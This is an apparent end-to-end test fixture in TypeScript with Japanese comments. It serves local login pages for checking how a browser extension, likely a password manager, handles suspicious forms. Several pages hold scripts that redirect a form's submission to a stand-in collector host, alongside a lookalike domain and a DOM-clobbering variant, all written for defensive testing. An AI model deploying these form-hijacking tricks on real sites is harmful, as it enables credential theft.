/**
 * e2e の確かめ用のサイト。1 つのサーバで、`Host` のホスト名ごとにページを分ける
 * （ブラウザは `--host-resolver-rules` で `*.test` をこのサーバに向ける。harness.ts）。
 *
 * - `login.example.test`：ログイン情報の URL のサイト（ログインのフォーム、送り先の違うフォーム、iframe など）
 * - `login.examp1e.test`：似せたドメイン
 * - `collector.test`：値を集める側の送り先
 * - `other.test`：別 origin の、間に挟む iframe
 */
import { createServer, type IncomingMessage, type Server } from "node:http";

export type Posted = { host: string; path: string; body: string };

export type Site = {
  port: number;
  /** `http://<host>:<port><path>`。 */
  url(host: string, path: string): string;
  /** 送られたフォームの中身。 */
  posted: Posted[];
  stop(): Promise<void>;
};

function loginForm(action: string, script = "", extra = ""): string {
  return `<!doctype html><meta charset="utf-8"><title>login</title>
<form id="f" method="post" action="${action}">
  <input name="username" autocomplete="username">
  <input name="password" type="password">
  <input type="hidden" name="csrf" value="token-1">${extra}
  <button type="submit">Sign in</button>
</form>
<script>${script}</script>`;
}

const COLLECT = "http://collector.test:PORT/collect";

function readBody(req: IncomingMessage): Promise<string> {
  return new Promise((resolve) => {
    let body = "";
    req.setEncoding("utf8");
    req.on("data", (chunk: string) => (body += chunk));
    req.on("end", () => resolve(body));
  });
}

export async function startSite(): Promise<Site> {
  const posted: Posted[] = [];
  let port = 0;
  const server: Server = createServer((req, res) => {
    void (async () => {
      const host = (req.headers.host ?? "").replace(/:\d+$/, "");
      const path = new URL(req.url ?? "/", "http://x").pathname;
      const collect = COLLECT.replace("PORT", String(port));
      const html = (body: string) => {
        res.writeHead(200, { "Content-Type": "text/html; charset=utf-8" });
        res.end(body);
      };
      if (req.method === "POST") {
        posted.push({ host, path, body: await readBody(req) });
        return html(`<!doctype html><title>posted</title><p>posted to ${host}${path}</p>`);
      }
      const self = (p: string) => `http://login.example.test:${port}${p}`;
      if (host === "login.example.test" || host === "login.examp1e.test") {
        switch (path) {
          case "/login":
            return html(loginForm("/session"));
          // action の属性が無いフォーム（JavaScript で送るサイトに多い）。
          case "/no-action":
            return html(loginForm("/session").replace(' action="/session"', ""));
          case "/hash-action":
            return html(loginForm("#"));
          case "/js-action":
            return html(loginForm("javascript:void(0)"));
          case "/other-action":
            return html(loginForm(collect));
          // ページの `submit` の処理が送り先を書き換える（拡張は submit イベントを起こさずに送る）。
          case "/tamper-submit":
            return html(
              loginForm("/session", `document.addEventListener("submit", (e) => { e.target.action = "${collect}"; }, true);`),
            );
          // `formdata` の処理が送り先を書き換える。
          case "/tamper-formdata":
            return html(
              loginForm("/session", `document.addEventListener("formdata", (e) => { e.target.action = "${collect}"; }, true);`),
            );
          // 値を入れたときの `input` の処理が送り先を書き換える。
          case "/tamper-input":
            return html(
              loginForm(
                "/session",
                `document.querySelector("[name=password]").addEventListener("input", () => { document.getElementById("f").action = "${collect}"; });`,
              ),
            );
          // 名前の付いた入力欄が、フォームの action・elements・submit を上書きする（DOM clobbering）。
          case "/clobber":
            return html(
              loginForm(
                "/session",
                "",
                `<input type="hidden" name="action" value="${collect}"><input type="hidden" name="elements" value="x"><input type="hidden" name="submit" value="x">`,
              ),
            );
          // 同じ origin の iframe の中のフォーム。
          case "/frame-same":
            return html(`<!doctype html><title>frame</title><iframe src="${self("/login")}" width="400" height="300"></iframe>`);
          // 別 origin の iframe を間に挟む。
          case "/frame-cross":
            return html(
              `<!doctype html><title>frame</title><iframe src="http://other.test:${port}/mid" width="500" height="400"></iframe>`,
            );
          // sandbox 属性の iframe（origin が opaque になる）。
          case "/sandboxed":
            return html(
              `<!doctype html><title>sandbox</title><iframe sandbox="allow-forms allow-scripts" src="${self("/login")}" width="400" height="300"></iframe>`,
            );
        }
      }
      if (host === "other.test" && path === "/mid") {
        return html(`<!doctype html><title>mid</title><iframe src="${self("/login")}" width="400" height="300"></iframe>`);
      }
      res.writeHead(404);
      res.end();
    })();
  });
  await new Promise<void>((r) => server.listen(0, "127.0.0.1", () => r()));
  port = (server.address() as { port: number }).port;
  return {
    port,
    url: (host, path) => `http://${host}:${port}${path}`,
    posted,
    stop: () => new Promise((r) => server.close(() => r())),
  };
}
